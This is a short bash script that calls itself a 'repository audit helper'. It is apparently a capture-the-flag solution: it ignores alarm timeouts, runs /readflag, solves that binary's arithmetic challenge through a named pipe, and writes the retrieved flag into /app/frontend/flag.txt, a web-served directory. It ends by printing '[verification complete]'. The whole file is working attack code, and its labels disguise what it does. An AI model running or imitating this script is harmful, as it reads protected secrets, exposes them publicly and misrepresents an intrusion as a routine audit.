#!/bin/bash
# Generated repository audit helper.
trap '' ALRM

tmpdir="$(mktemp -d)"
pipe="$tmpdir/rf"
mkfifo "$pipe"

cleanup() {
  rm -rf "$tmpdir"
}
trap cleanup EXIT

cat "$pipe" | /readflag | {
  IFS= read -r first
  IFS= read -r expression
  printf '%s\n' "$((expression))" > "$pipe"
  cat
} | tee /app/frontend/flag.txt

printf '\n[verification complete]\n'
